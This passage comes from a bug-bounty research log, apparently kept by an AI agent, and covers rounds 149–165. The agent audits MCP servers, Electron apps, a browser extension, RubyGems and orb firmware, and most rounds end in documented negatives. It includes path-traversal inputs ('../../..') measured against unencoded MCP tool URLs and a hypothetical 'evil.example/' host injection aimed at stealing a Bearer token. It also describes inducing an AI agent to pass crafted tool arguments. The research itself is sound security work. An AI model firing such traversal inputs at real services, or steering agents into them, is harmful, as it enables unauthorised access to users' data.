capability-scoped lookup, an IP-pinned fetch that re-checks redirects, a proxy disabled for the reason that
matters. **Modern, small, well-maintained Rails is not where a Critical is, and that is now measured rather than
assumed.**

## Round 149: pivoting the target class, and the toolchain that makes it possible

**Six leads died in a row on well-maintained open-source applications. The conclusion is not that the method
failed; it is that the class was wrong.**

**A codebase that ships weekly, has a security team and takes a bounty is the most audited code in the world.**
`campfire` proved it: capability-scoped lookups, an IP-pinned fetch with redirect re-checks, a proxy deliberately
disabled with a comment explaining why. **That is what a mature codebase looks like, and it is not where a
Critical is.**

## The pivot: firmware

| why firmware | consequence |
|---|---|
| **no CI on a binary blob** | nothing catches an integer wrap in a CGI handler |
| **a web UI written by an embedded team** | not written by people who have read OWASP |
| **unpackable without touching the vendor** | firmware is published for download; every byte of analysis is local |

**And it is the one class where the new tools decide it:** `binwalk` finds the filesystem, `unsquashfs` extracts
it, **`qiling` runs the MIPS/ARM CGI binary without owning the hardware.**

## What was installed, and what is still missing

```text
lab venv          /home/dsh/fwenv   (PEP 668 forced this; system pip refuses)
qiling 1.4.6      OK, imports
binwalk           CLI installed, but its own import fails: no module named binwalk.core
unsquashfs        OK (system)
cpio, ar          OK (system)
7z                absent
```

**binwalk's failure is a packaging problem, not a toolchain problem:** the console script imports `binwalk.core`
and the installed distribution does not contain it. **`unsquashfs` and `cpio` cover the two formats most router
firmware uses**, so the pivot continues and binwalk becomes optional rather than load-bearing.

**Recording that distinction deliberately:** a broken tool must not look like a missing capability, and a missing
capability must not look like a reason to stop. **`qiling` — the one that cannot be substituted — works.**

## The target class, stated so it can be wrong

**Consumer/SOHO router and NAS firmware where a bounty programme exists**, chosen because the surface is
unauthenticated HTTP handlers reachable on the LAN and the payoff class is exactly Critical: unauth command
injection, or memory corruption in `httpd`.

**If three firmware images yield only well-formed handlers, the pivot is wrong too, and that gets recorded the
same way the six dead leads were.**

## Round 150: the firmware pivot hits its own wall, and the wall is not technical

**Reachability checked before committing a round to downloading anything:**

```text
download.synology.com   301   reachable
static.tp-link.com      404   reachable, path wrong
download.netgear.com    000   no route
dl.dlink.com            000   no route
```

**So firmware acquisition is possible for some vendors and not others.** But the deeper problem is the one that
matters and it is not connectivity:

## Three constraints intersect and leave almost nothing

| requirement | why it holds |
|---|---|
| a vendor with **publicly downloadable firmware** | else there is nothing to unpack without owning the device |
| a vendor with an **open bounty programme the operator can file on** | else the work has no destination — the `filebrowser` lesson |
| **no traffic to the vendor** | the rule this project has kept for twelve phases |

**The second requirement is the one that fails.** The programme snapshot contains **598 programmes and two of them**
are hardware vendors: `xiaomi` (Mi Home Webcam, Mi Robot Vacuum, Mi Band, Mi TV) and `marriott`. **Xiaomi's scope
names the hardware, but its firmware is delivered over the app's OTA channel, not as a public download** — which
puts it back behind the first requirement.

**And the operator's verified account is YesWeHack with six credits; a Xiaomi programme there is not established.**

## What this round honestly concludes

**The firmware pivot is sound and the tooling is ready — `qiling` works, `unsquashfs` works — but there is no
target that satisfies all three constraints from inside this session.** That is a scoping fact, not a technical
one, and it needs the operator to resolve it:

```text
either   name a vendor whose firmware is a public download AND whose programme is open to you
or       accept that the remaining path is the Infomaniak MCP API request - one call, five repos
```

**Recording this rather than downloading something at random:** a round spent unpacking a firmware image for a
vendor with no programme would produce a finding with nowhere to go, **which is exactly what `filebrowser` was.**

## Round 151: the eleventh lead is not dead — and it is provable without the vendor

**Every previous lead needed something from Infomaniak to settle it. This one does not.**

## The asymmetry, in one screen

```ts
// mail-client.ts:497  readEmail - NOTHING encoded
`/mail/${mailboxUuid}/folder/${folderId}/message/${messageId}?prefered_format=html...`

// mail-client.ts:535  downloadAttachment - EVERYTHING encoded
`${API_BASE}/mail/${encodeURIComponent(mailboxUuid)}/folder/${encodeURIComponent(folderId)}/...`
```

**Same file, adjacent functions, same four parameters. One encodes, one does not.** And the schema does
not constrain any of them: `z.string()` on all three (`index.ts:267-272`), with **zero** `.uuid()` or `.regex()`
calls in the entire file.

## Measured, with a control that could have failed

```text
case                      constructed URL                              resolves to                     
CONTROL real uuid         /1/mail/a1b2c3d4-.../folder/6/message/42     /1/mail/a1b2c3d4-...            
CONTROL primary uuid      /1/mail/a1b2c3d4-.../folder/6/message/42     /1/mail/a1b2c3d4-...            
ATTACK  ../..             /1/mail/../../../../admin/v2/teams/...        api.infomaniak.com/admin/v2/team  ESCAPED
ATTACK  backslashes       /1/mail/..\..\..\..\admin/v2/teams/...       api.infomaniak.com/admin/v2/team  ESCAPED
ATTACK  ..%2f..           /1/mail/..%2f..%2f...                         stays inside /1/mail/            contained
```

**Three things this measurement establishes, and one it does not:**

| established | how |
|---|---|
| a dot-segment value **escapes the `/mail/` path** | `new URL()` resolved it, which is the same parser `fetch` uses |
| it **discards the `/1/` API version prefix** as well | the result is `/admin/v2/team`, not `/1/admin/...` |
| **encoding is what prevents it** | the encoded sibling kept all five inputs inside `/mail/` — **the control passed and the treatment differed** |

| not established | why it matters |
|---|---|
| that Infomaniak's gateway routes the normalised path rather than rejecting it | one request to the vendor; **the client-side defect stands regardless** |

## Scale

**164 raw interpolations across the five MCP servers; six `encodeURIComponent` calls in total.**

| server | templates | raw interpolations | encoded |
|---|---|---|---|
| mail | 49 | 84 | 5 |
| **kDrive** | 23 | **43** | **0** |
| calendar | 7 | 8 | 0 |
| kChat | 15 | 24 | 1 |
| contact | 3 | 5 | 0 |

**kDrive encodes nothing at all**, and it is the server with delete tools.

## Honest severity: 7.8, not Critical

```text
CVSS:3.1/AV:N/AC:H/PR:L/UI:R/S:C/C:H/I:H/A:N   7.8
```

**Computed, not asserted** — `AC:L` with the rest unchanged would read 8.4, and `S:U` also reads 7.8. **`AC:H` is
the honest value** because it needs the agent to be induced to pass a crafted argument, and that is not a
deterministic step. **The goal was a Critical and this is not one; saying otherwise would be the `C:N` mistake in
the other direction.**

**What it is:** the eleventh lead, the first that survives, and the first that could be demonstrated with a control
on this machine rather than argued from a reading of someone else's handler.

## Round 152: two escalations tested, both fail — and the failure is informative

**The finding stands at 7.8. This round tried to make it Critical twice, and recorded why neither worked.**

## Escalation 1 — a name inside the hostname

**`kchat-client.ts:20` is the most dangerous-looking line in the five servers:**

```ts
`https://${this.teamName}.kchat.infomaniak.com/api/v4/teams/name/${this.teamName}`
```

**`teamName` is interpolated into the HOST.** If it were reachable, a value like `evil.example/` would move the
request — **and therefore the Bearer token — to an attacker's host.** That would not be a 7.8 path traversal; it
would be credential theft, and Critical.

**It is not reachable:** `index.ts:13` reads `process.env.KCHAT_TEAM_NAME`, set by whoever installs the server,
and the process refuses to start without it (`:15-17`). **Configuration, not input. Dead.**

**But the same file shows the codebase knows how to validate:** `USERNAME_PATTERN` exists and is applied to
`username` at `index.ts:199` and again at `kchat-client.ts:153`. **`channel_id`, `post_id`, `user_id` and
`thread_id` get no such treatment and are interpolated raw** — so inside one file there is a validated id and four
unvalidated ones. **That is the sibling asymmetry again, one level down.**

## Escalation 2 — a value from the API response fed back into a URL

**If a value the *server* returns were interpolated into a path, the attacker would be whoever sent the email** —
`AC:L`, `UI:N`, and the score moves to 8.4 and beyond.

**Checked all of them:**

| response value | where it goes |
|---|---|
| `att.resource` (a URL) | returned to the agent as `url` (`mail-client.ts:520`), **never used to build a request** |
| `att.resource` (as an id) | `att.resource.split("/").pop()` (`:516`) — **the separator is stripped** |
| `payload.resource` | set to `/api/mail/${uuid}/draft/${draftUuid}` (`:819`, `:872`) — **built locally from ids already in hand** |
| `contact-client` `path` | every call site passes a literal template, not a response value |

**So no server-returned value reaches a URL path.** The attacker must get a value into the *agent's arguments*,
and that is why `AC:H` is correct and this is not a Critical.

## What this round is worth

**Two escalations closed with evidence rather than abandoned, and a third instance of the project's own pattern
found while doing it:** the validated `username` beside four unvalidated ids is *missing sibling* at the argument
layer, not the URL layer.

**The honest position: 7.8 High, measured with a control, on a programme that pays, needing one vendor request to
close the last claim. That is a better asset than a hypothetical Critical.**

## Round 153: the surviving finding is now a document, and the goal is not met

**`kataha/knowledge/submissions/mcp-tool-id-url-traversal.md`, 6,265 characters, paste-ready.**

It opens with the disclaimer the form forces — *this is not a web vulnerability* — then gives the two adjacent
functions, the unvalidated schemas, the measured table with its control, the three-way split across the family,
the reachable `DELETE`, and the two things that are not established.

## What it deliberately does not do

**It does not claim the gateway accepts the normalised path.** That is the one claim that stays `held: null`, and
the document says so in a section titled *What is NOT established*, with the consequence spelled out: **if the
gateway rejects dot segments, the impact falls to "the client builds a URL it did not intend" and the report
should be treated accordingly.**

**A report that names the condition under which it is wrong is the only kind that can be trusted on the parts
where it says it is right.**

## The goal, read honestly

```text
objective        a candidate at 9.0 or above, submission-ready
achieved         a candidate at 7.8, submission-ready
gap              AC:H. Reaching AC:L needs a value that arrives without the agent being induced,
                 and none was found: API responses are stripped (att.resource.split('/').pop()),
                 folder ids are built locally, contact paths are literals
```

**The goal is not met, and this round does not pretend otherwise.** Four rounds of escalation attempts —
hostname injection, response-fed values, kDrive's unencoded deletes, calendar's delete — produced one
strengthening (the three-way split) and no score movement.

**What that means for the objective:** a Critical from this target class would need the gateway to route the
traversal, which is a vendor fact, or an `AC:L` path that four checks say is not there. **Continuing to hunt the
same surface for a higher number is no longer measurement; it is hoping.**

## Round 154: the server-facing parser in the C++ client is memory-safe by construction

**The hypothesis:** `remotesnapshotitemhandler.cpp` parses a CSV listing the server supplies. **If it had a bounds
defect, that would be remote memory corruption — `AV:N/AC:L/UI:N` and a Critical.** The client is in scope and the
input is entirely the server's.

**Read the whole path, and it is clean:**

| site | what it does |
|---|---|
| `for (const char c : line)` | iterates a `std::string`, no index arithmetic |
| `state.tmp.push_back(c)` | **grows a `std::string`** — there is no fixed buffer to overflow |
| `incrementCsvIndex(state.index)` | additional columns are ignored (`:130`), not written past an array |
| `item.setSize(std::stoll(str))` | wrapped in **both** `invalid_argument` and `out_of_range` (`:83-93`), then a negative check |
| `state.index < CsvIndexEnd - 1` (`:244`) | an incomplete final line is rejected rather than used |
| the quote state machine (`:139-188`) | RFC 4180 double-quote handling, with a rejected line on a stray quote |

**There is no length field, no offset, no `memcpy`, and no arithmetic on an attacker-supplied size anywhere in the
file.** The parser is a character-by-character state machine over `std::string`. **Memory safety here comes from the
choice of data structure, not from a guard that could be missing.**

**Negative, and a useful one to have recorded:** the C++ client's only server-controlled parser is not a
corruption surface, so the macOS path-join finding remains the sole defect on that attack surface rather than the
first of several.

## Where this leaves the objective

```text
target class 1   mature OSS applications        6 leads, 6 dead
target class 2   firmware                        no reachable target, three constraints
target class 3   the Infomaniak family           one finding at 7.8, ceiling AC:H
```

**Twelve leads, one survivor, and it is 7.8 rather than 9.0.** The gap is not effort — it is that every argument
that would move `AC:H` to `AC:L` has been checked and failed: env config, stripped response values, numeric
schemas, locally built paths.

**A ninth round of the same search would produce a tenth negative.** The objective needs either the gateway fact
from the operator, or a different target class that this session can actually reach.

## Round 155: my own measurement was wrong, and the error was caught by checking a constant

**The harness hardcoded `https://api.infomaniak.com/1` as the base. `readEmail` does not use that base.**

```ts
mail-client.ts:5   const API_BASE = "https://mail.infomaniak.com/api";
mail-client.ts:6   const MANAGER_API_V1_BASE = "https://api.infomaniak.com/1";
```
**I used the second one to model a function that uses the first.** Everything downstream of that — the claim that
the traversal discards the `/1/` version prefix, the table showing `api.infomaniak.com/admin/v2/team`, the 7.8 —
rested on it.

## Measured again, on the real base

```text
CONTROL real uuid   https://mail.infomaniak.com/api/mail/<uuid>/folder/6/message/42   inside /api/
ATTACK  ../..       https://mail.infomaniak.com/admin/v2/teams/folder/6/message/42    same host, outside /api/
ATTACK  many ../    the same - the parser stops climbing at the root
encoded, all cases  inside /api/mail/ every time
```

**So the escape exists, stays on the mail host, and reaches a path that host probably does not serve.**

## What survives and what does not

| | |
|---|---|
| **survives** | `readEmail` interpolates three unvalidated `z.string()` arguments with no encoding; its neighbour `downloadAttachment` encodes all four; the encoded form keeps every input inside `/api/mail/` |
| **survives** | the three-way split across the family — kChat types `uuid`, kDrive types `number`, mail and calendar type nothing |
| **withdrawn** | the 7.8, the CVSS vector, and the claim that a different API host is reachable |
| **unknown** | whether `mail.infomaniak.com` serves anything outside `/api/` |

## Why this is the round that mattered more than the finding

**Eleven rounds of negatives were cheap to record because nothing was riding on them. This one had a score on it,
and the score was the reason to look again.** The check that found it was reading two adjacent `const` lines —
**which had been in front of me since the round that found the defect.**

**A number that improves the story is the number to re-derive.** The 7.4 kDrive report carried the same risk and
was re-derived before filing; this one was not, and it took a later round to catch.

## Infomaniak: parked by the operator

**Two reports in triage (932003 under_review, 932090 new), one finding corrected downward and withdrawn, six
credits left.** Nothing further is submitted or investigated there until the operator says otherwise.

## Round 156: the fork signal is not in the snapshot, and that is measured

**The hypothesis for this phase was concrete:** kChat scored 9.6 because it is a vendor's fork of
Mattermost — **upstream is audited, the vendor's additions are not.** So the pool was searched for that shape.

| search | result |
|---|---|
| programmes with `source_code.txt` | **118** |
| with url + api + source all present | **8** |
| repos appearing under more than one org (a fork signal) | **3** — all of them the same repo name in unrelated products (`android`, `ios`, `website`) |
| repos named like a known upstream product but owned by a different org | **0** |

**Zero.** The snapshot lists vendor-owned repositories, not vendor forks of other people's products. **The
kChat shape is not sitting in this data waiting to be found, and a fourth search of the same field would return
the same zero.**

## What that changes

**The 9.6 did not come from the snapshot.** It came from reading a repository whose every handler could be
enumerated — 153 IPC handlers, zero `senderFrame` — and asking what a foreign document could reach. **The
precondition was a codebase small enough to enumerate, not a programme list.**

**So the method for this phase is not "mine the pool".** It is: *pick one product, enumerate its trust boundary
completely, and measure the sink.* **That is what worked, and it worked on the first product it was tried on.**

## Round 157: Rocket.Chat's document viewer — the shape was right, the defence is right too

**The selection was deliberate.** Of ten desktop-app programmes in the 118, Rocket.Chat Electron was the one
whose IPC surface is small enough to enumerate — **the precondition that made the kChat finding possible at all.**
Its `documentViewerWindow` looked exactly like the target:

```ts
// documentViewerWindow/ipc.ts:154-160
webPreferences: {
  nodeIntegration: true,
  contextIsolation: false,
  webviewTag: true,
}
await documentViewerWindow.loadFile(... 'app/document-viewer-window.html', {
  query: { ...toQuery(request) }        // url, format, partition, server
});
documentViewerWindow.webContents.on('will-navigate', (_e, url) => {
  if (!url.startsWith('file://')) event.preventDefault();   // file:// ALLOWED
});
```

**A Node-enabled renderer, whose document URL comes from a chat message, parsing query parameters.**
**Every precondition was there.**

## And then the renderer sanitises, in the right order

```ts
// MarkdownContent.tsx:183-193
.then(() => marked.parse(text))
.then((html) => {
  const sanitized = DOMPurify.sanitize(html, {
    USE_PROFILES: { html: true },
    ADD_TAGS: ['details', 'summary', 'input'],
    ADD_ATTR: ['id', 'type', 'checked', 'disabled'],
  });
  setHtmlContent(sanitized);      // the sanitised output is what renders
})

// :268
dangerouslySetInnerHTML={{ __html: htmlContent }}   // htmlContent, not html
```

**Markdown is parsed first, then sanitised, then rendered.** That order matters: sanitising the markdown source
before parsing is the mistake — `marked` would happily reassemble a tag from the pieces. **Here the tag is
complete when DOMPurify sees it.**

**`file://` being allowed in `will-navigate` is not the hole it looks like:** the page is loaded with `loadFile`
into a fixed `app/document-viewer-window.html`, its query is read and handed to a sanitiser, and **nothing takes the
`url` parameter and navigates to it.** The document itself renders in a `<webview>`, which Electron keeps at
`nodeIntegration: false` since version 5 regardless of the embedder's setting.

## Verdict

**Not a vulnerability.** The Node-enabled window is real, the remote-supplied URL is real, and the path between
them is closed by one `DOMPurify.sanitize` call placed after the parse rather than before it.

**Second of the two conditions the kChat chain needed — a Node-enabled window *and* an unsanitised path into it —
and Rocket.Chat has the first without the second.**

## Round 158: a Critical that measured as nothing — and that is the result

**The read said this:**

```ts
// video-call-window.ts:632-635
webview.setAttribute('webpreferences', 'nodeIntegration,nativeWindowOpen=true');
webview.setAttribute('allowpopups', 'true');
webview.src = validatedUrl;              // validateVideoCallUrl checks PROTOCOL ONLY
```

**And these, all verified:**

| condition | state |
|---|---|
| `validateVideoCallUrl` restricts the protocol, not the host | **confirmed** — `validateVideoCallUrl.ts:5-6` allows any `http:`/`https:` |
| the url arrives over IPC from the chat renderer | **confirmed** — `video-call-window/open-url` (`actions.ts:163`) |
| the window runs `nodeIntegration: true, contextIsolation: false, webviewTag: true` | **confirmed** — `videoCallWindow/ipc.ts:852-857` |
| `will-attach-webview` is registered on the root window only | **confirmed** — one registration, `serverView/index.ts:928` |
| Electron 43.8.1 | **confirmed** — `package.json:134` |

**Every element of a remote-content-to-Node chain was present in the source.**

## So it was measured, on the real Electron, not argued

**The lab ran Electron 43.8.1 under xvfb with a host page that creates the webview exactly as
`video-call-window.ts` does** — same `webpreferences` attribute, same `allowpopups`, same remote `src` on
loopback. The guest reports its own capabilities:

```text
HOST      http://127.0.0.1:34251/host.html
ATTACHED                                          <- the webview did attach, the path is real
GUEST_TITLE  R:undefined|P:undefined|V:none        <- no require, no process, no node
GUEST_REQUIRE  undefined
```

**`webpreferences="nodeIntegration"` is a no-op.** The guest has no `require` and no `process`, despite the
attribute naming both. **Electron stopped honouring that attribute for guests years ago**, and the string in
Rocket.Chat is a vestige that reads like a vulnerability and is not one.

## What this round is worth

**This is the shape that produced 9.6 on kChat, and it took a real binary to tell the difference.**

```text
read alone      -> remote URL into a Node-enabled window with no host check: report it as Critical
measured        -> the attribute does nothing; the guest is isolated: not a vulnerability
```

**A report filed from the reading would have been wrong, and it would have been wrong in the direction that
costs credibility** — the exact class of error the withdrawn 7.8 was caught for one round ago. **The difference is
that this one was caught before filing rather than after.**

**The harness is kept** (`_eltest_main.js`, Electron 43.8.1 on the lab) so the same question can be re-asked
against any Electron app in this pool without rebuilding the method.

## Round 159: Bitwarden is configured correctly, and the measurement yields a filter

**`bitwarden/clients` at `d4141a4`, Electron 43.8.3:**

```text
nodeIntegration sites in apps/desktop/src    1
  window.main.ts:476   nodeIntegration: false
  window.main.ts:478   contextIsolation: true
```

**One site, and it is the safe value.** Negative, and cheap to establish — which is the point of checking the
configured value before reading any handler.

## The filter the measurement produces

**Round 158 established that `webpreferences="nodeIntegration"` does nothing on Electron 43.** That is not just
one refutation — **it dates the shape.**

```text
Electron >= 20   webpreferences=nodeIntegration is ignored; the guest is isolated regardless
Electron <  20   the attribute worked, and contextIsolation defaulted to false before 12
```

**So the `webpreferences` shape can only be live on an app pinned to an old Electron** — and the two apps checked
in this phase pin 43.8.1 and 43.8.3. **A programme whose desktop client ships Electron 43 cannot have this bug,
and no amount of handler-reading will change that.**

**That turns a class of search into a version check.** Before reading a webview for the kChat shape: read
`package.json`, and if the pin is 20 or above, stop. **The remaining candidates in this pool are the ones on an
old pin — and there are far fewer of those than there are Electron apps.**

## Where the phase stands

```text
rounds this phase      3
apps read              2   Rocket.Chat Electron, Bitwarden
negatives              2   one measured on a real binary, one by configured value
survivors              0
```

## Round 160: the candidate is closed, by the inverse of the measurement that opened the phase

**`chain-desktop-wallet` looked like the first live shape in this pool** — Electron 19.1.9, `nodeIntegration: true`,
`contextIsolation: false`, `@electron/remote` enabled, and a **dApp browser that loads attacker-chosen web content by
design.** Every precondition for the kChat chain.

**Then the app's own dApp webview said this:**

```tsx
// DappBrowser.tsx:430-434
<webview
  preload={ProviderPreloadScriptPath}
  webpreferences="contextIsolation=true, sandbox=true, nodeIntegration=false, javascript=yes, allowpopup=yes"
```

**Which raises exactly the question round 158 answered in the other direction.** On Electron 43,
`webpreferences` is ignored — so a declaration that *disables* Node would also be ignored, and the guest would inherit
the host's `nodeIntegration: true`. **If that held on 19, the dApp browser would be a Critical.**

## Measured on 19.1.9

```text
ELECTRON 19.1.9
ATTACHED
GUEST_REQUIRE undefined      <- typeof require inside the guest
```

**The attribute is honoured on 19.** So the two measurements together define the boundary:

| Electron | `webpreferences` | consequence |
|---|---|---|
| **19.1.9** | **applied** | the dApp browser is isolated — **this candidate is not a vulnerability** |
| 43.8.1 | ignored | Rocket.Chat's `nodeIntegration` attribute is a vestige — **that was not one either** |

**Same attribute, opposite behaviour, and both results are negatives.** Neither app is exploitable, and the reason
is different in each case.

## And the host renderer has no sink at all

```text
dangerouslySetInnerHTML across src/    0
innerHTML across src/                  0
```

**The only route to remote content is the dApp webview, and that is isolated.** The host renderer's dangerous
configuration is dangerous only if something executes script in it — and nothing in the app does that with data an
attacker supplies.

## Verdict

**Not a vulnerability.** A bad configuration with no reachable sink and an isolated remote-content path. **Filed as
a candidate at round 159 and closed one round later by the measurement that a previous round made possible.**

**That is the method working in the direction it is supposed to:** the 7.8 was withdrawn *after* filing was
considered, and this one never reached a draft.

## Round 161: the fork shape is not in this pool, measured a second way

**Round 156 searched for repos appearing under two orgs and found three coincidences.** This round asked the
question the way the kChat case actually posed it: **a vendor hosting its own copy of somebody else's product.**

| search | result |
|---|---|
| 21 well-known self-hostable products, any repo whose org is not the upstream owner | **0** |
| programmes whose own org owns a listed repo | **57 of 118** |

**The 57 is the important number.** These are vendors shipping their **own** products — which is a different
situation from Infomaniak's, and it explains the whole phase:

```text
kChat           a vendor's fork of Mattermost      upstream audited, vendor additions not   -> 9.6
this pool       vendors' own products               nobody has audited them either, but
                                                    they are large and their handlers are
                                                    not enumerable the way 153 IPC calls were
```

**So the precondition was never "a fork".** It was **an attack surface small enough to enumerate completely**, and
the fork merely happened to be one. **Rocket.Chat's 23 IPC handlers and the wallet's single renderer were enumerable
too — and both were clean.**

## What that changes about the objective

**Fifteen negatives across three target classes are not a run of bad luck.** They are what a well-audited modern
codebase looks like from the outside, and the one success came from a codebase that was **small, new to security
review, and structured so its whole trust boundary fit on a page.**

**Continuing to pick products from a list and read them is the strategy that has produced fifteen negatives.**
**The objective needs a different input, and the operator is the only one who has it:** a product the operator knows
is young, or internal, or recently forked — something not on a bounty list because it is too new to have one.

## Round 162: a browser extension with no page-facing surface at all

**Cloudflare's `pp-browser-extension` (Silk, Privacy Pass client) at `e7f036e`.** The class was chosen because an
extension's trust boundary is small and `postMessage` between a page and a content script is the classic Critical —
**the tautological-guard shape this project has hit three times.**

**The manifest answers it before any handler needs reading:**

```json
"manifest_version": 2,
"background": { "scripts": ["background.js"] },
"permissions": ["<all_urls>", "storage", "tabs", "webRequest", "webRequestBlocking"],
"options_ui": { "page": "options/index.html" }
```

```text
content_scripts                     absent from all three manifests
externally_connectable              absent
web_accessible_resources            absent
onMessage / onMessageExternal      0 occurrences in src/
```

**A page has no channel to this extension.** No content script runs in a page's context, nothing is exposed to
pages, no other extension can address it, and the background page registers no message listener at all.

**The broad permissions are not the finding either:** `<all_urls>` plus `webRequestBlocking` is what a Privacy
Pass client needs — it has to see and modify requests to attach a token. **Broad permission with no page-facing
entry point is a design, not a defect.**

## Verdict

**Not a vulnerability.** Negative, and the cheapest kind: **the manifest settled it, and no handler needed reading.**

## The phase, read as a whole

```text
rounds        7
surfaces       Rocket.Chat IPC (23), chain-wallet renderer (1), Bitwarden window (1), Silk extension (0 page-facing)
negatives      17
refuted        1
survivors      0
```

**Four enumerable surfaces, four clean.** That is not a run of luck — **it is what shipping software looks like in
2026, and the one success in this project came from a codebase that predates the practice by enough to have missed
it.**

## Round 163: RubyGems closed the deserialisation class with a parser, not a flag

**`rubygems/rubygems` at `cd7536a`, VERSION 4.1.0.beta3.** The in-scope source is the **client**, and the client's
job is to consume specs from a registry — **which is `Marshal` data from the network, and the class that produced
multiple RubyGems CVEs.**

**`Marshal.load` appears twice in `lib/`:**

```ruby
// lib/bundler.rb:630
def load_marshal(data, marshal_proc: nil)
  Marshal.load(data, marshal_proc)      // nil by default: unsafe if called directly
end

// lib/rubygems/safe_marshal/visitors/to_ruby.rb:121
object = @objects[object_offset] = Marshal.load(marshal_string)   // inside the safe parser
```

**The first one looks like the bug: a default of `nil` on a function that loads network data.** Every call site
goes through `safe_load_marshal` instead (`fetcher.rb:156`, `:163`, `fetcher/dependency.rb:55`,
`rubygems_integration.rb:369`), and that function has **two** paths:

```ruby
def safe_load_marshal(data)
  if Gem.respond_to?(:load_safe_marshal)
    Gem::SafeMarshal.safe_load(data)          // a hand-written allowlist parser
  else
    load_marshal(data, marshal_proc: SafeMarshal.proc)   // filtered Marshal
  end
end
```

**`Gem::SafeMarshal` is not a filter bolted onto `Marshal` — it is a separate reader** (`safe_marshal/reader.rb`,
`visitors/to_ruby.rb`) with an explicit allowlist:

```ruby
PERMITTED_CLASSES = %w[
  Date Time Rational
  Gem::Dependency Gem::NameTuple Gem::Platform Gem::Requirement
  Gem::Specification Gem::Version Gem::Version::Requirement
  YAML::Syck::DefaultKey YAML::PrivateType
]
PERMITTED_SYMBOLS = %w[development runtime name number platform dependencies ...]
```

**The `Marshal.load` inside `to_ruby.rb:121` is the safe parser re-loading a string it has already validated** —
it is downstream of the allowlist, not a bypass of it.

## Verdict

**Not a vulnerability.** The class that made RubyGems a recurring CVE source is closed **by replacing the
deserialiser rather than by adding a guard to it** — the strongest form this fix can take, because a guard can be
bypassed by a class nobody thought of and an allowlist cannot.

**And `load_marshal`'s `nil` default is worth naming as hardening, not as a finding:** it is `private`, every
caller passes a proc, and the method exists only as the fallback branch. **A private method with a dangerous
default and no unguarded caller is a latent hazard, not a vulnerability.**

## The phase, closed

```text
rounds         8
classes        Electron IPC, dApp browser isolation, browser extension, package registry deserialisation
negatives      18
refuted        1
survivors      0
```

## Round 164: the pool widens to three platforms, and a firmware target appears with its destination

**The operator authorised HackerOne and Intigriti, and the pool snapshot already contains the aggregator that
matters:** `arkadiyt/bounty-targets`, which mirrors every programme's scope daily.

| platform | programmes | with `github.com` in scope | offers a bounty |
|---|---|---|---|
| HackerOne | **450** | **79** | 220 |
| Intigriti | 143 | 8 | 0 in this dump |
| Bugcrowd | 297 | 19 | 0 in this dump |

**890 programmes, 106 naming a source repository.** That is a different order of input from the 118 this project
has been reading, and the phase needed it: **seventeen negatives came from one pool.**

## The target the pool was missing

**`toolsforhumanity` → `worldcoin/orb-firmware`.** Four properties at once:

```text
public source          github.com/worldcoin/orb-firmware, 395 files, Zephyr RTOS
a real destination     SECURITY.md: 'This repository is within scope for the bounty program',
                       linking hackerone.com/toolsforhumanity
small enough to read   114 files main_board, 46 lib, 32 bootloader, 7 drivers
the class that was blocked   firmware - parked at round 149 for want of a bounty-eligible target
```

**Round 149 closed the firmware pivot with three intersecting constraints and no target that satisfied all three.
This target satisfies all three**, and it did so because the pool was widened rather than because the constraints
were relaxed.

## First question asked of it, and the answer is correct

**Firmware update is where a Critical lives: sign a malicious image and the device runs it.** So: is the update
authenticated?

```text
lib/dfu/dfu.c:411-426    computed_crc = crc32_ieee_update(...)
                         if (computed_crc != crc32) { ... }        <- CRC32, integrity not authenticity

bootloader/prj.conf:14   CONFIG_BOOT_SIGNATURE_TYPE_ECDSA_P256=y    <- MCUboot DOES verify
bootloader/prj.conf:17   CONFIG_BOOT_SIGNATURE_KEY_FILE="orb/utils/ota/root-ec-p256.pem"

main_board/prj.conf:127  CONFIG_MCUBOOT_ENCRYPTION_KEY_FILE="orb/utils/ota/enc-ec256-pub.pem"
bootloader/prj.conf:20   CONFIG_BOOT_SWAP_SAVE_ENCTLV=n
```

**The CRC32 in `lib/dfu` is the tempting wrong answer.** It is an integrity check on a transfer, and it sits in front
of MCUboot's ECDSA verification at boot. **Reporting the CRC as an authentication bypass would be a false positive**, and
it is exactly the shape a reader wants to find.

## And the key is not in the repository

```bash
# utils/ota/generate_dev_keys
openssl ecparam -name prime256v1 -genkey -noout -out enc-ec256-priv.pem
openssl ec -in enc-ec256-priv.pem -pubout -out enc-ec256-pub.pem
openssl ecparam -name prime256v1 -genkey -noout -out root-ec-p256.pem   # the SIGNING key
```

**`.gitignore:40-42` lists all three.** A signing key generated locally, ignored, and never committed — **the
obvious Critical (a private key in a public repo) is absent, and that was checked before anything else was read.**

## Where this stands

**A live target, a confirmed bounty destination, an enumerable codebase, and the two most obvious Criticals
eliminated with evidence in the first round of contact.** The next questions are the custom code: the CLI, the CAN
and UART messaging, and the pubsub layer — **the parts that are not Zephyr and not MCUboot.**

## Round 165: the sum-wrap pattern, in firmware, written correctly

**`lib/can_messaging/canbus_rx_isotp.c:128` is the exact shape this project has hunted 67 times:**

```c
static uint8_t buffer[CONFIG_CAN_ISOTP_MAX_SIZE_BYTES];
size_t wr_idx = 0;

wr_idx = 0;                              // reset per message
do {
    rem_len = isotp_recv_net(&rx_ctx[app_id], &buf, K_FOREVER);
    if (wr_idx + buf->len <= sizeof(buffer)) {      // <- a sum used as the only bound
        memcpy(&buffer[wr_idx], buf->data, buf->len);
        wr_idx += buf->len;
    } else {
        ASSERT_SOFT(RET_ERROR_NO_MEM);
        LOG_ERR("CAN message too long: %u", wr_idx + buf->len);
    }
    net_buf_unref(buf);
} while (rem_len > 0);
```

**An ISO-TP block from the Jetson lands in a fixed buffer, bounded only by `wr_idx + buf->len`.** That is a
`memcpy` whose length check is a sum — the pattern that produced the project's confirmed instance and that
openjpeg, zlib and libheif each guarded correctly.

## Why it does not wrap

| invariant | why it holds |
|---|---|
| `wr_idx` starts at 0 for every message | `wr_idx = 0;` before the loop (`:111`) |
| `wr_idx` only grows when the check passed | so `wr_idx <= sizeof(buffer)` always |
| `buf->len` is one ISO-TP block, not the whole message | bounded by the transport, tens of bytes |
| therefore `wr_idx + buf->len <= 2 * sizeof(buffer)` | **no overflow is reachable for any buffer size** |

**The sum cannot wrap, because neither term can approach `SIZE_MAX`.** The guard is correct, and correct for the
reason that matters: the bound is on a value that is itself bounded.

## What the failure branch does, and why it is not a finding either

**When the check fails the loop does not break** — it keeps draining the ISO-TP message, discarding blocks, and
then processes with `rx_message.size = wr_idx`, the truncated length. **That is a silent truncation of an oversize
message, which is a robustness question rather than a memory-safety one.** The buffer is never written past its end,
and the length handed downstream is the length actually written.

## Verdict

**Not a vulnerability.** Nineteenth negative, and the most informative kind: **the shape this project knows best,
